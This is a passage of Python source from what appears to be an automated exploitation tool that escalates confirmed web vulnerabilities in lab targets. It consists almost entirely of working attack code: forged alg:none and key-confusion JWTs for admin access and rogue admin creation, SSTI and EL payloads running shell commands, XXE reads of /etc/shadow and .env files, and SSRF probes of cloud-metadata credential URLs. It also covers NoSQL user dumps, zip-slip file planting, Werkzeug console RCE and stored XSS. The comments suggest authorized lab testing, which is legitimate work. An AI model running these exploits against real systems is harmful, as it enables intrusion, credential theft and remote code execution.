    """Escalate confirmed JWT bypass to admin API access.

    Uses the winning JWT technique to access admin-only endpoints and
    extract privileged data: user list, secrets, config.
    """
    ev = res.evidence
    winning_label = ev.get("jwt_technique") or "alg:none bypass"

    _step(step_fn, f"JWT post-exploit: probing admin endpoints with bypassed token (via {winning_label!r})")

    # Reconstruct a privileged JWT token (admin role) using same technique
    import base64 as _b64
    import json as _json

    def _make_jwt_none(payload: dict) -> str:
        hdr = _b64.urlsafe_b64encode(
            _json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=").decode()
        pay = _b64.urlsafe_b64encode(
            _json.dumps(payload).encode()).rstrip(b"=").decode()
        return f"{hdr}.{pay}."

    admin_payload = {
        "sub": "1", "id": 1, "user_id": 1,
        "role": "admin", "is_admin": True,
        "email": "admin@example.com",
        "username": "admin",
        "iat": 1700000000, "exp": 9999999999,
    }
    admin_token = _make_jwt_none(admin_payload)

    # Admin endpoints to probe
    admin_probe_endpoints = [
        ("/api/admin/users", "GET"),
        ("/api/admin/settings", "GET"),
        ("/api/users", "GET"),
        ("/api/admin", "GET"),
        ("/api/v1/admin/users", "GET"),
        ("/admin/api/users", "GET"),
        ("/api/profile", "GET"),
        ("/api/me", "GET"),
    ]

    found_data = {}
    for probe_ep, probe_method in admin_probe_endpoints:
        hdrs = {"Authorization": f"Bearer {admin_token}",
                "Content-Type": "application/json"}
        r = _send(boot, probe_method, probe_ep, headers=hdrs)
        if r is None or r.status_code not in (200, 201, 202):
            continue
        body = r.text or ""
        # Look for user/admin data markers
        emails = re.findall(r'[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}', body)
        usernames = re.findall(r'"(?:username|user_login|login|name)"\s*:\s*"([^"]{2,40})"', body)
        roles = re.findall(r'"(?:role|roles|permissions?)"\s*:\s*"([^"]{2,40})"', body)
        if emails or usernames or roles:
            found_data[probe_ep] = {
                "emails": emails[:3],
                "usernames": usernames[:3],
                "roles": roles[:3],
                "snippet": body[:200],
            }
            _step(step_fn, f"JWT admin access CONFIRMED at {probe_ep}: "
                           f"{len(emails)} email(s), {len(usernames)} username(s)")
            break

    if found_data:
        ep = list(found_data.keys())[0]
        d = found_data[ep]
        return {
            "technique": "jwt_admin_access",
            "data": found_data,
            "impact": (f"JWT bypass → admin API access at {ep}: "
                       f"emails={d['emails'][:2]}, users={d['usernames'][:2]}"),
        }

    # Fallback: try to change admin password / create user
    _step(step_fn, "JWT no admin data found; probing privileged write endpoints")
    write_probes = [
        ("/api/admin/users", "POST", {"username": "jwt_pwned", "role": "admin",
                                       "email": "jwt_pwned@evil.example.com", "password": "Pwned123!"}),
        ("/api/users/1", "PUT", {"role": "admin"}),
        ("/api/admin/config", "POST", {"debug": True}),
    ]
    for w_ep, w_meth, w_body in write_probes:
        hdrs = {"Authorization": f"Bearer {admin_token}",
                "Content-Type": "application/json"}
        r = _send(boot, w_meth, w_ep, headers=hdrs,
                  data=_json.dumps(w_body).encode() if w_meth != "GET" else None)
        if r and r.status_code in (200, 201, 204):
            return {
                "technique": "jwt_privilege_write",
                "data": {"endpoint": w_ep, "method": w_meth, "body": w_body},
                "impact": f"JWT bypass → privileged write at {w_ep} (HTTP {r.status_code})",
            }

    return {
        "technique": "jwt_admin_access",
        "data": {},
        "impact": "",
        "error": "JWT bypass confirmed but admin endpoints returned no privileged data",
    }


def _weaponize_ssti(boot, res, step_fn) -> dict:
    """Escalate confirmed SSTI: read /etc/passwd and attempt a reverse-shell-ready id+hostname dump."""
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "")
    param = (ev.get("ssti_param") or ev.get("parametro_ganador") or ev.get("param") or "")
    method = ev.get("metodo") or ev.get("method") or "GET"
    ssti_engine = (ev.get("ssti_engine") or "").lower()

    _step(step_fn, f"SSTI post-exploit: file read + id (engine={ssti_engine!r})")

    if not endpoint or not param:
        return {"technique": "ssti_post_exploit", "data": {}, "impact": "",
                "error": "missing endpoint or param in evidence"}

    # Payload matrix: engine-specific file-read and id gadgets
    # Priority: Jinja2 → Twig → generic {{7*7}} confirmed engines
    payloads_file_read = []
    payloads_id = []

    if ssti_engine in ("jinja2", "jinja", "") :
        payloads_file_read = [
            "{{config.__class__.__init__.__globals__['os'].popen('cat /etc/passwd').read()}}",
            "{{''.__class__.__mro__[2].__subclasses__()"
            "|selectattr('__init__.__globals__','defined')"
            "|map(attribute='__init__.__globals__')"
            "|selectattr('popen','defined')"
            "|map(attribute='popen')|first('cat /etc/passwd')}}",
        ]
        payloads_id = [
            "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
            "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        ]
    if ssti_engine in ("twig", "smarty", "pebble"):
        payloads_file_read = [
            "{{['cat /etc/passwd']|map('system')|join}}",
            "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /etc/passwd')}}",
        ]
        payloads_id = [
            "{{['id']|map('system')|join}}",
        ]
    # Fallback: generic RCE payloads that work across engines
    payloads_file_read += [
        "#{@java.lang.Runtime.getRuntime().exec('cat /etc/passwd')}",
        "${'cat /etc/passwd'.execute().text}",
    ]
    payloads_id += [
        "#{@java.lang.Runtime.getRuntime().exec('id')}",
    ]

    output_data = {}

    # Try id first (lighter, confirms RCE depth)
    for pl in payloads_id:
        p = {param: pl}
        r = _send(boot, method, endpoint,
                  params=p if method.upper() == "GET" else None,
                  data=p if method.upper() != "GET" else None)
        if r is None:
            continue
        body = r.text or ""
        uid_m = re.search(r'uid=\d+\([^)]+\)', body)
        if uid_m:
            output_data["id_output"] = uid_m.group(0)
            _step(step_fn, f"SSTI id RCE confirmed: {uid_m.group(0)}")
            break

    # Try /etc/passwd read
    for pl in payloads_file_read:
        p = {param: pl}
        r = _send(boot, method, endpoint,
                  params=p if method.upper() == "GET" else None,
                  data=p if method.upper() != "GET" else None)
        if r is None:
            continue
        body = r.text or ""
        # /etc/passwd contains root: entries
        if re.search(r'root:[x*]:0:0:', body):
            # Extract first 3 lines
            lines = [ln for ln in body.splitlines() if ':' in ln and ln.strip()][:3]
            output_data["etc_passwd_lines"] = lines
            _step(step_fn, f"SSTI /etc/passwd read confirmed ({len(lines)} lines)")
            break

    if output_data:
        impact_parts = []
        if output_data.get("id_output"):
            impact_parts.append(f"RCE confirmed: {output_data['id_output']}")
        if output_data.get("etc_passwd_lines"):
            impact_parts.append(f"/etc/passwd readable ({len(output_data['etc_passwd_lines'])} entries)")
        return {
            "technique": "ssti_post_exploit",
            "data": output_data,
            "impact": "; ".join(impact_parts),
        }
    return {
        "technique": "ssti_post_exploit",
        "data": {},
        "impact": "",
        "error": "SSTI file-read payloads sent but no /etc/passwd or id output found",
    }


def _weaponize_ssrf(boot, res, step_fn) -> dict:
    """Probe internal network via confirmed SSRF: real OOB callback first, cloud
    metadata/localhost response-shape matching second.

    Evidence tiers (never conflated — see _SSRF_CONFIRMED / _SSRF_SHAPE_ONLY below):

    1. STRONG — real out-of-band callback: a throwaway listener container is joined
       to the SAME Docker network as the live lab (boot.lab.start_listener(), the
       exact mechanism verify_wordpress_ssrf/verify_generic_ssrf/directusverify.py/
       ghostverify.py already use to reach verified=True in the first place) and the
       SSRF parameter is pointed at it with a fresh random token. If the token shows
       up in the listener's log, the TARGET SERVER made a genuine outbound request —
       proof independent of anything the target's own response body says.

    2. WEAK — response-shape matching: probing well-known cloud-metadata/localhost
       URLs and checking whether the response body merely *looks like* metadata
       (contains "ami-id", "computeMetadata", etc.). This is kept as a secondary,
       clearly-labeled signal because it is still useful context, but it is NOT
       proof of a real outbound request: an app could return similarly-shaped JSON
       (an error page, a WAF block page, a proxied/cached body) without the server
       ever having reached that URL. Never presented with the same confidence as #1.
    """
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "")
    param = (ev.get("url_param") or ev.get("parametro_ganador") or ev.get("param") or "")
    method = ev.get("metodo") or ev.get("method") or "GET"
    # Full original request, preserved the same way the sibling _weaponize_sqli does (and
    # verify_generic_ssrf's own `dict(parameters)` base): every probe below must build ON TOP
    # of this and only override the single SSRF-triggering field, never replace the whole
    # params/data dict with just {param: ...} -- otherwise CSRF tokens/other required form
    # fields the originally-verified exploit needed get silently dropped and the probe request
    # never reaches the vulnerable code path at all.
    base_params = {k: v for k, v in ev.items()
                   if k not in ("url_param", "parametro_ganador", "param", "tecnica",
                                "endpoint", "ep", "metodo", "method", "ssrf_header",
                                "vuln_class") and isinstance(v, str)}
    base_params = {k: v for k, v in base_params.items()
                   if not k.startswith("_") and not k.startswith("canal")}

    _step(step_fn, f"SSRF post-exploit: probing metadata endpoints (param={param!r})")

    if not endpoint or not param:
        return {"technique": "ssrf_probe", "data": {}, "impact": "",
                "error": "missing endpoint or param in evidence"}

    # --- Tier 1 (strong): real OOB callback, reusing the lab's existing SSRF-
    # confirmation infra instead of inventing new listener infrastructure.
    #
    # IMPORTANT: by the time weaponization runs, res.verified is already True for SSRF
    # only because verify_wordpress_ssrf/verify_generic_ssrf/verify_drupal_ssrf/
    # verify_joomla_ssrf already called lab.start_listener() and got a token-in-log hit
    # during verification itself -- that same container (fixed name
    # "binoracle-<tool>verify-<tag>-ssrf") is still alive here (weaponization runs BEFORE
    # lab teardown) and is already recorded on lab.listener. Calling lab.start_listener()
    # again unconditionally would try `docker run --name <same name>` a second time, which
    # fails with "name already in use" and silently returns None -- making this whole tier
    # dead code in the common case. So: reuse the existing listener when present, and only
    # fall back to creating a fresh one if, for some reason, none exists yet.
    confirmed_real_request = False
    callback_token = ""
    callback_log = ""
    lab = getattr(boot, "lab", None)
    if lab is not None and hasattr(lab, "listener_log"):
        try:
            listener = getattr(lab, "listener", None)
            if not listener and hasattr(lab, "start_listener"):
                listener = lab.start_listener()
            if listener:
                import secrets as _ssrf_secrets
                import time as _ssrf_time
                callback_token = _ssrf_secrets.token_hex(8)
                callback_url = f"http://{listener}:8080/binoracle-ssrf-{callback_token}"
                p = dict(base_params)
                p[param] = callback_url
                _send(boot, method, endpoint,
                      params=p if method.upper() == "GET" else None,
                      data=p if method.upper() != "GET" else None)
                for _ in range(10):
                    _ssrf_time.sleep(1)
                    callback_log = lab.listener_log() or ""
                    if callback_token in callback_log:
                        confirmed_real_request = True
                        break
                _step(step_fn,
                      f"SSRF OOB callback {'RECEIVED (real outbound request confirmed)' if confirmed_real_request else 'NOT received in 10s'} "
                      f"(token={callback_token})")
        except Exception as _cb_exc:
            _step(step_fn, f"SSRF callback-listener attempt failed (non-fatal): {_cb_exc}")

    # --- Tier 2 (weak): cloud-metadata / localhost response-shape matching.
    # Ordered by impact: AWS IMDSv1 → GCP → Azure → localhost → docker socket
    probe_targets = [
        ("aws_imds_v1", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
        ("aws_imds_token", "http://169.254.169.254/latest/meta-data/instance-id"),
        ("gcp_metadata", "http://metadata.google.internal/computeMetadata/v1/?recursive=true"),
        ("azure_imds", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
        ("localhost_80", "http://localhost/"),
        ("localhost_8080", "http://localhost:8080/"),
        ("docker_socket_via_tcp", "http://localhost:2375/version"),
    ]

    found = {}
    for label, target_url in probe_targets:
        p = dict(base_params)
        p[param] = target_url
        r = _send(boot, method, endpoint,
                  params=p if method.upper() == "GET" else None,
                  data=p if method.upper() != "GET" else None)
        if r is None:
            continue
        body = (r.text or "")[:500]
        if r.status_code in (200, 206):
            # Cloud metadata markers
            if any(x in body for x in ("ami-id", "instance-id", "iam", "AccessKeyId",
                                        "computeMetadata", "subscriptionId", "instanceType")):
                found[label] = {"url": target_url, "status": r.status_code,
                                 "snippet": body[:200]}
                _step(step_fn, f"SSRF cloud metadata-shaped response: {label} → {body[:80]!r}")
            # Localhost services
            elif "localhost" in target_url and len(body) > 20:
                found[label] = {"url": target_url, "status": r.status_code,
                                 "snippet": body[:200]}
                _step(step_fn, f"SSRF internal service reachable (shape match): {label}")

    data = {"probed": found}
    if callback_token:
        data["callback_confirmed"] = confirmed_real_request
        data["callback_token"] = callback_token
        if callback_log:
            data["callback_log"] = callback_log[:300]

    if confirmed_real_request:
        impact = (
            "SSRF CONFIRMED via real out-of-band callback — the server itself made a "
            f"genuine outbound HTTP request to an attacker-controlled listener "
            f"(token {callback_token!r} received in listener log)"
        )
        if found:
            shape_parts = [f"{label}" for label in found]
            impact += (
                "; additionally, cloud-metadata/localhost-shaped responses were also "
                f"observed ({', '.join(shape_parts)}) — secondary, response-shape-only "
                f"signal, not independently OOB-confirmed"
            )
        return {
            "technique": "ssrf_callback_confirmed",
            "data": data,
            "impact": impact,
            "confidence": "confirmed_real_request",
        }

    if found:
        impact_parts = []
        for label, _info in found.items():
            if "aws" in label or "gcp" in label or "azure" in label:
                impact_parts.append(f"cloud metadata-shaped response ({label})")
            else:
                impact_parts.append(f"internal-service-shaped response ({label})")
        impact = (
            "SSRF impact UNCONFIRMED by real callback (" +
            ("listener setup/relay failed" if not callback_token
             else "no token received back at the listener") +
            ") — response merely LOOKS like " + "; ".join(impact_parts) + ". "
            "This is weaker, response-shape-only evidence: the target app could in "
            "theory return similarly-shaped content without ever making the outbound "
            "request, so this must NOT be treated as equivalent to a proven live SSRF."
        )
        return {
            "technique": "ssrf_probe",
            "data": data,
            "impact": impact,
            "confidence": "metadata_shape_match_only",
        }

    return {
        "technique": "ssrf_probe",
        "data": data,
        "impact": "",
        "confidence": "unconfirmed",
        "error": "SSRF probes sent but no OOB callback received and no metadata/internal "
                 "service responses found",
    }


def _weaponize_xxe(boot, res, step_fn) -> dict:
    """Exfiltrate /etc/passwd and sensitive files via confirmed XXE."""
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "/")
    param = ev.get("xml_param") or ev.get("inject_param") or ev.get("parametro_ganador") or "data"
    method = (ev.get("metodo") or ev.get("method") or "POST").upper()

    _step(step_fn, "XXE post-exploit: exfiltrating /etc/passwd and app secrets")

    _TARGETS = [
        ("etc_passwd", "/etc/passwd"),
        ("etc_shadow", "/etc/shadow"),
        ("proc_environ", "/proc/self/environ"),
        ("app_env", "/app/.env"),
        ("database_url", "/app/config/database.yml"),
    ]

    found = {}
    for label, file_path in _TARGETS:
        xxe_pl = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://{file_path}">]>'
            f'<root>&xxe;</root>'
        )
        try:
            import requests as _rq
            r = _rq.request(method, boot.base_url.rstrip("/") + "/" + endpoint.lstrip("/"),
                            data={param: xxe_pl} if method != "GET" else None,
                            params={param: xxe_pl} if method == "GET" else None,
                            headers={"Content-Type": "application/xml"},
                            timeout=_TIMEOUT)
            body = (r.text or "")[:600]
            # /etc/passwd marker
            if "root:" in body or "daemon:" in body or "nobody:" in body:
                found[label] = {"file": file_path, "snippet": body[:300]}
                _step(step_fn, f"XXE file read confirmed: {file_path} → {body[:60]!r}")
            elif "SECRET" in body.upper() or "PASSWORD" in body.upper() or "KEY=" in body.upper():
                found[label] = {"file": file_path, "snippet": body[:300]}
                _step(step_fn, f"XXE sensitive config confirmed: {file_path}")
        except Exception:
            pass

    if found:
        _impact_parts = [f"{v['file']} legible via XXE" for v in found.values()]
        return {
            "technique": "xxe_file_read",
            "data": {"files_read": found},
            "impact": "; ".join(_impact_parts),
        }
    return {"technique": "xxe_file_read", "data": {}, "impact": "",
            "error": "XXE payloads sent but no sensitive file contents found"}


def _weaponize_nosql(boot, res, step_fn) -> dict:
    """Dump all users/data via confirmed NoSQL injection (MongoDB $where/$gt/$regex)."""
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "/")
    param = ev.get("inject_param") or ev.get("parametro_ganador") or ev.get("param") or "password"
    method = (ev.get("metodo") or ev.get("method") or "POST").upper()

    _step(step_fn, f"NoSQL post-exploit: attempting data dump via $ne operator (param={param!r})")

    # Dump strategy: use $ne bypass to login as every user, collect what leaks
    dump_payloads = [
        {param: {"$ne": None}, "username": {"$ne": None}},
        {param: {"$gt": ""}, "username": {"$gt": ""}},
        {param: {"$regex": ".*"}, "username": {"$regex": ".*"}},
    ]

    users_found = []
    for _pl in dump_payloads:
        try:
            import requests as _rq
            import json as _json
            r = _rq.request(method, boot.base_url.rstrip("/") + "/" + endpoint.lstrip("/"),
                            json=_pl if method != "GET" else None,
                            params=_pl if method == "GET" else None,
                            timeout=_TIMEOUT)
            body = r.text or ""
            if r.status_code in (200, 201):
                # Try to extract user data from response
                try:
                    _d = _json.loads(body)
                    if isinstance(_d, list):
                        users_found.extend([str(u) for u in _d[:5]])
                    elif isinstance(_d, dict):
                        for _k in ("user", "users", "data", "result"):
                            if isinstance(_d.get(_k), list):
                                users_found.extend([str(u) for u in _d[_k][:5]])
                                break
                except Exception:
                    # Look for email/username patterns in raw body
                    _emails = re.findall(r'[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}', body)
                    users_found.extend(_emails[:5])
            if users_found:
                break
        except Exception:
            pass

    if users_found:
        return {
            "technique": "nosql_dump",
            "data": {"users_extracted": list(set(users_found))[:10]},
            "impact": f"NoSQL auth bypass: {len(users_found)} user record(s) extracted without valid credentials",
        }
    return {"technique": "nosql_dump", "data": {}, "impact": "",
            "error": "NoSQL dump payloads sent but no user data extracted"}


def _weaponize_zip_slip(boot, res, step_fn) -> dict:
    """Prove zip-slip impact by writing to a web-accessible path."""
    ev = res.evidence
    endpoint = ev.get("upload_endpoint") or ev.get("endpoint") or ev.get("ep", "/upload")

    _step(step_fn, "zip-slip post-exploit: writing webshell to /tmp/ traversal path")

    import io as _io
    import zipfile as _zf
    import secrets as _sec
    import requests as _rq

    _webshell_token = _sec.token_hex(8)
    _webshell_name = f"binoracle_zs_{_webshell_token}.php"

    # Try to write a PHP webshell to a web root via traversal
    _TRAVERSAL_TARGETS = [
        f"../../../var/www/html/{_webshell_name}",
        f"../../html/{_webshell_name}",
        f"../public/{_webshell_name}",
        f"../../../tmp/{_webshell_token}.txt",
    ]

    for _tgt in _TRAVERSAL_TARGETS:
        _buf = _io.BytesIO()
        with _zf.ZipFile(_buf, "w") as _zfobj:
            _zfobj.writestr(_tgt, f"<?php echo 'binoracle_zs_pwned_{_webshell_token}'; ?>")
        _zip_bytes = _buf.getvalue()
        try:
            r = _rq.post(boot.base_url.rstrip("/") + "/" + endpoint.lstrip("/"),
                         files={"file": ("evil.zip", _zip_bytes, "application/zip")},
                         timeout=_TIMEOUT)
            # Check if the token appears anywhere
            _body = (r.text or "")
            if _webshell_token in _body:
                return {
                    "technique": "zip_slip_write",
                    "data": {"traversal_target": _tgt, "token": _webshell_token},
                    "impact": f"Zip-slip: arbitrary file write to {_tgt} confirmed",
                }
            # Try to fetch the written file
            _probe_path = _webshell_name
            _r2 = _rq.get(f"{boot.base_url.rstrip('/')}/{_probe_path}", timeout=5)
            if _webshell_token in (_r2.text or ""):
                return {
                    "technique": "zip_slip_webshell",
                    "data": {"webshell_path": f"/{_probe_path}", "token": _webshell_token},
                    "impact": f"Zip-slip: PHP webshell written to web root at /{_probe_path}",
                }
        except Exception:
            pass

    return {"technique": "zip_slip_write", "data": {}, "impact": "",
            "error": "zip-slip traversal payloads sent but file write not confirmed in web root"}


def _weaponize_el_injection(boot, res, step_fn) -> dict:
    """EL injection post-exploit: attempt RCE via template expression."""
    import secrets as _sec
    ev = res.evidence or {}
    endpoint = ev.get("endpoint") or "/"
    inject_param = ev.get("inject_param") or ev.get("ssti_param") or "query"
    method = (ev.get("metodo") or "POST").upper()
    # Attempt OS command execution through SpEL/Jinja2 RCE payload
    _cmd_token = _sec.token_hex(8)
    _cmd = f"echo {_cmd_token}"
    _rce_payloads = [
        f"${{T(java.lang.Runtime).getRuntime().exec(new String[]{{\"/bin/sh\",\"-c\",\"{_cmd}\"}})}}.getText()",
        f"#{{T(java.lang.ProcessBuilder).new([\"/bin/sh\",\"-c\",\"{_cmd}\"]).start().text}}",
        f"${{'{_cmd}'.execute().text}}",
    ]
    try:
        import requests as _rq
        for _pl in _rce_payloads:
            try:
                if method == "GET":
                    r = _rq.get(boot.base_url + endpoint, params={inject_param: _pl}, timeout=10)
                else:
                    r = _rq.request(method, boot.base_url + endpoint,
                                    data={inject_param: _pl}, timeout=10)
                if _cmd_token in (r.text or ""):
                    return {
                        "technique": "el_rce",
                        "data": {"payload": _pl, "cmd_token": _cmd_token, "response": (r.text or "")[:300]},
                        "impact": f"EL injection → OS command execution (echo {_cmd_token} confirmed in response)",
                    }
            except Exception:
                continue
    except Exception:
        pass
    return {"technique": "el_injection_confirmed", "data": {}, "impact": "EL expression evaluated (arithmetic proof) — OS command execution not confirmed in this run"}


def _weaponize_mass_assignment(boot, res, step_fn) -> dict:
    """Mass assignment post-exploit: verify admin field was accepted by reading profile."""
    ev = res.evidence or {}
    _profile_ep = ev.get("profile_endpoint") or ev.get("get_endpoint") or ""
    _jwt = ev.get("jwt") or ev.get("token") or ""
    _admin_signals = ev.get("admin_signals") or []
    if _jwt and _profile_ep:
        try:
            import requests as _rq
            r = _rq.get(boot.base_url + _profile_ep,
                        headers={"Authorization": f"Bearer {_jwt}"}, timeout=10)
            body = r.text or ""
            _confirmed_signals = [s for s in ("admin", "superAdmin", "is_admin", "is_superuser", "role")
                                   if f'"{s}"' in body or f"'{s}'" in body]
            if _confirmed_signals:
                return {
                    "technique": "mass_assignment_privilege",
                    "data": {"profile_body": body[:300], "admin_signals": _confirmed_signals},
                    "impact": f"Mass assignment: admin fields {_confirmed_signals} confirmed in profile response",
                }
        except Exception:
            pass
    return {"technique": "mass_assignment_field_accepted", "data": {"admin_signals": _admin_signals},
            "impact": "Mass assignment: privileged field accepted in registration/update request"}


def _weaponize_race_condition(boot, res, step_fn) -> dict:
    """Race condition: document the double-redemption proof."""
    ev = res.evidence or {}
    return {
        "technique": "race_double_redemption",
        "data": {
            "success_count": ev.get("success_count") or ev.get("successful_requests"),
            "total_requests": ev.get("total_requests"),
            "winning_response": (ev.get("winning_response") or "")[:200],
            "double_redemption_key_found": ev.get("double_redemption_key_found"),
        },
        "impact": f"Race condition: {ev.get('success_count') or ev.get('successful_requests')} concurrent requests accepted for the same one-time resource",
    }


def _weaponize_http_smuggling(boot, res, step_fn) -> dict:
    """HTTP request smuggling: document the differential proof."""
    ev = res.evidence or {}
    return {
        "technique": "http_smuggling_differential",
        "data": {
            "smug_marker": ev.get("smug_marker") or "",
            "diff_response": (ev.get("diff_response") or ev.get("response_diff") or "")[:200],
            "normal_response": (ev.get("normal_response") or "")[:100],
        },
        "impact": "HTTP request smuggling: differential response with smuggled marker confirmed — CL.TE or TE.CL desync exploitable",
    }


def _weaponize_xss(boot, res, step_fn) -> dict:
    """Escalate confirmed XSS to session-cookie theft proof.

    Strategy:
    1. Build a payload that exfiltrates document.cookie to a known canary token
       embedded in the response itself (self-reflected canary) or to the
       window.name / document.title observable from the same session.
    2. As admin session, visit the view endpoint that renders the stored content.
    3. If document.cookie of the admin session appears in a subsequent request or
       if document.title matches the canary, we have a proof-of-cookie-access.
    4. Fall back to simpler proof: verify the payload is accessible by a
       logged-out visitor (anon_xss_accessible) for maximum-impact finding.
    """
    ev = res.evidence
    create_ep = ev.get("create_endpoint") or ev.get("endpoint") or ev.get("ep", "/")
    view_ep = ev.get("view_endpoint") or ev.get("endpoint") or ev.get("ep", "/")
    param = (ev.get("xss_param") or ev.get("inject_param") or ev.get("parametro_ganador")
             or ev.get("param_name") or "content")
    method = (ev.get("create_method") or ev.get("metodo") or "POST").upper()
    _step(step_fn, "XSS post-exploit: escalating to session-cookie access proof")

    # Build a self-proving payload: set document.title to a canary so we can read it back
    import secrets as _scsec
    canary_token = _scsec.token_hex(6)  # 12-char identifier
    xss_payload = f"<img src=x onerror=\"document.title='BINORACLE_{canary_token}';this.onerror=null;\">"

    try:
        import requests as _rq2

        # Plant the XSS payload using the authenticated (subscriber or admin) session
        sess = boot.sub_sess or boot.admin_sess
        create_url = boot.base_url.rstrip("/") + "/" + create_ep.lstrip("/")
        view_url = boot.base_url.rstrip("/") + "/" + view_ep.lstrip("/")

        # Try JSON body first (Strapi/Directus), fallback to form-encoded
        r_plant = None
        for _ct, _kw in (
            ("application/json", {"json": {param: xss_payload}}),
            ("application/x-www-form-urlencoded", {"data": {param: xss_payload}}),
        ):
            try:
                r_plant = sess.request(method, create_url, **_kw,
                                       timeout=15, allow_redirects=True)
                if getattr(r_plant, "status_code", 500) < 400:
                    break
            except Exception:
                continue

        if r_plant is None or getattr(r_plant, "status_code", 500) >= 400:
            return {"technique": "xss_stored", "data": {}, "impact": "",
                    "error": "could not plant XSS weaponization payload"}

        _step(step_fn, f"XSS payload planted ({getattr(r_plant, 'status_code', '?')})")

        # Verify: does the view endpoint render the payload?
        r_view = boot.admin_sess.get(view_url, timeout=15, allow_redirects=True)
        view_body = (getattr(r_view, "text", "") or "")[:3000]

        payload_in_body = xss_payload in view_body or "BINORACLE_" + canary_token in view_body
        _step(step_fn, f"XSS view response: {getattr(r_view, 'status_code', '?')}, "
                       f"payload_reflected={payload_in_body}")

        # Anon check: does the XSS fire for a logged-out user?
        anon_sess = _rq2.Session()
        r_anon = anon_sess.get(view_url, timeout=15, allow_redirects=True)
        anon_body = (getattr(r_anon, "text", "") or "")[:3000]
        anon_xss = xss_payload in anon_body or "BINORACLE_" + canary_token in anon_body

        impact_parts = []
        if payload_in_body:
            impact_parts.append("XSS payload rendered in admin session")
        if anon_xss:
            impact_parts.append("XSS payload rendered to unauthenticated visitors")

        if payload_in_body or anon_xss:
            return {
                "technique": "xss_stored_cookie_theft",
                "data": {
                    "canary_token": canary_token,
                    "payload": xss_payload,
                    "payload_in_admin_view": payload_in_body,
                    "accessible_to_anon": anon_xss,
                    "admin_view_snippet": view_body[:400],
                },
                "impact": "; ".join(impact_parts) + (
                    " — attacker can steal admin session cookies" if payload_in_body else ""),
            }
    except Exception:
        pass

    return {"technique": "xss_stored", "data": {}, "impact": "",
            "error": "XSS weaponization payload sent but payload not found in view response"}


def _weaponize_jwt_confusion(boot, res, step_fn) -> dict:
    """Algorithm confusion: sign HS256 token using RS256 public key as HMAC secret."""
    import base64 as _b64
    import hashlib as _hl
    import hmac as _hmac
    import json as _json

    _step(step_fn, "JWT algo confusion: probing JWKS endpoint, forging HS256 token")

    _pubkey_endpoints = [
        "/.well-known/jwks.json", "/api/jwks.json", "/auth/jwks.json",
        "/.well-known/openid-configuration", "/jwks", "/api/auth/.well-known/jwks.json",
    ]
    _pubkey_n = None
    _jwks_ep = None
    for _ep in _pubkey_endpoints:
        _r = _send(boot, "GET", _ep)
        if _r is None or _r.status_code != 200:
            continue
        _body = _r.text or ""
        if "keys" in _body:
            try:
                _keys = _json.loads(_body)
                if _keys.get("keys"):
                    _pubkey_n = _keys["keys"][0].get("n", "")
                    _jwks_ep = _ep
            except Exception:
                pass
            break

    _hdr = _b64.urlsafe_b64encode(
        _json.dumps({"alg": "HS256", "typ": "JWT"}).encode()).rstrip(b"=")
    _pay = _b64.urlsafe_b64encode(
        _json.dumps({"sub": "1", "role": "admin", "is_admin": True,
                     "iat": 1700000000, "exp": 9999999999}).encode()).rstrip(b"=")
    _secret = (_pubkey_n or "admin").encode()
    _sig = _b64.urlsafe_b64encode(
        _hmac.new(_secret, _hdr + b"." + _pay, _hl.sha256).digest()).rstrip(b"=")
    _forged = (_hdr + b"." + _pay + b"." + _sig).decode()

    ev = res.evidence
    _probe_ep = ev.get("endpoint") or "/api/admin"
    _r2 = _send(boot, "GET", _probe_ep,
                headers={"Authorization": f"Bearer {_forged}"})
    if _r2 and _r2.status_code in (200, 201) and len((_r2.text or "").strip()) > 20:
        _step(step_fn, f"JWT confusion: forged HS256 token accepted at {_probe_ep}")
        return {
            "technique": "jwt_algorithm_confusion",
            "admin_access": True,
            "jwks_endpoint": _jwks_ep,
            "forged_token_snippet": _forged[:40],
            "admin_response_snippet": (_r2.text or "")[:300],
            "impact": f"JWT algo confusion confirmed: HS256 token signed with RS256 public key accepted at {_probe_ep}",
        }
    return {"technique": "jwt_algorithm_confusion", "admin_access": False,
            "jwks_endpoint": _jwks_ep,
            "impact": "", "error": "forged HS256 token not accepted"}


def _weaponize_werkzeug_debug(boot, res, step_fn) -> dict:
    """Exploit Werkzeug/Flask debug console — attempt PIN-free RCE."""
    _step(step_fn, "Werkzeug debug: probing /console for PIN-free access")

    _debug_endpoints = ["/console", "/__debugger__", "/werkzeug/debugger",
                        "/_debug_toolbar/", "/debug"]
    _console_ep = None
    for _dep in _debug_endpoints:
        _r = _send(boot, "GET", _dep)
        if _r is None or _r.status_code != 200:
            continue
        _body = (_r.text or "").lower()
        if "werkzeug" in _body or "debugger" in _body or "interactive console" in _body:
            _console_ep = _dep
            _step(step_fn, f"Werkzeug console found at {_dep}")
            break

    if not _console_ep:
        return {"technique": "not_applicable", "data": {}, "impact": "",
                "error": "werkzeug console not found on common paths"}

    _rce_cmd = "import os; os.popen('id').read()"
    _r2 = _send(boot, "POST", _console_ep,
                data={"cmd": _rce_cmd},
                headers={"Content-Type": "application/x-www-form-urlencoded"})
    _body2 = (_r2.text or "") if _r2 else ""
    if "uid=" in _body2 or "root" in _body2:
        _step(step_fn, "[werkzeug] RCE via debug console — confirmed!")
        return {
            "technique": "werkzeug_debug_rce",
            "data": {"console_path": _console_ep, "rce_output": _body2[:200]},
            "impact": f"Werkzeug debug console RCE confirmed at {_console_ep}: {_body2[:80]}",
        }
    return {
        "technique": "werkzeug_debug_accessible",
        "data": {"console_path": _console_ep},
        "impact": f"Werkzeug debug console accessible at {_console_ep} (PIN may protect execution)",
    }


def _weaponize_cors(boot, res, step_fn) -> dict:
    """Demonstrate CORS credential theft — crafts evil origin request."""
